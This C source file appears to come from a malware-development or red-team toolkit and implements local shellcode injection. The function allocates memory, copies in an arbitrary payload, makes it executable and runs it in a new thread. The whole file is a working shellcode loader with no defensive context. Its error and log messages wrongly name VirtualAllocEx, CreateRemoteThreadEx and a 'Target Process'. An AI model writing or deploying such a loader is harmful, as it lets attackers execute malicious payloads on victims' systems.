#include "ShellcodeInjection.h"

BOOL ShellcodeInjection
(
	_In_ PVOID Payload,
	_In_ SIZE_T PayloadSize
)
{

	BOOL	State			= TRUE;
	PVOID	PayloadBuffer	= NULL;
	PVOID	ThreadHandle	= NULL;
	DWORD	dwOldProtection = 0;

	if (!(PayloadBuffer = VirtualAlloc(NULL, PayloadSize, (MEM_COMMIT | MEM_RESERVE), PAGE_READWRITE)) || PayloadBuffer == NULL)
	{
		PRINT_ERROR("VirtualAllocEx");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Successfully allocated %zu Bytes to PayloadBuffer!", PayloadSize);

	RtlCopyMemory(PayloadBuffer, Payload, PayloadSize);

	INFO("Successfully Wrote %zu Bytes to Target Process!", PayloadSize);

	if (!VirtualProtect(PayloadBuffer, PayloadSize, PAGE_EXECUTE_READ, &dwOldProtection))
	{
		PRINT_ERROR("VirtualProtectEx");
		State = FALSE; goto _END_FUNC;
	}

	if ((ThreadHandle = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)PayloadBuffer, NULL, 0, NULL)) == NULL)
	{
		PRINT_ERROR("CreateRemoteThreadEx");
		State = FALSE; goto _END_FUNC;
	}

	INFO("Waiting For Thread To Finish Executing...");

	WaitForSingleObject(ThreadHandle, INFINITE);

	OKAY("DONE!");

_END_FUNC:

	if (ThreadHandle != NULL && ThreadHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ThreadHandle);

	if (PayloadBuffer != NULL)
		VirtualFree(PayloadBuffer, 0, MEM_RELEASE);

	return State;

}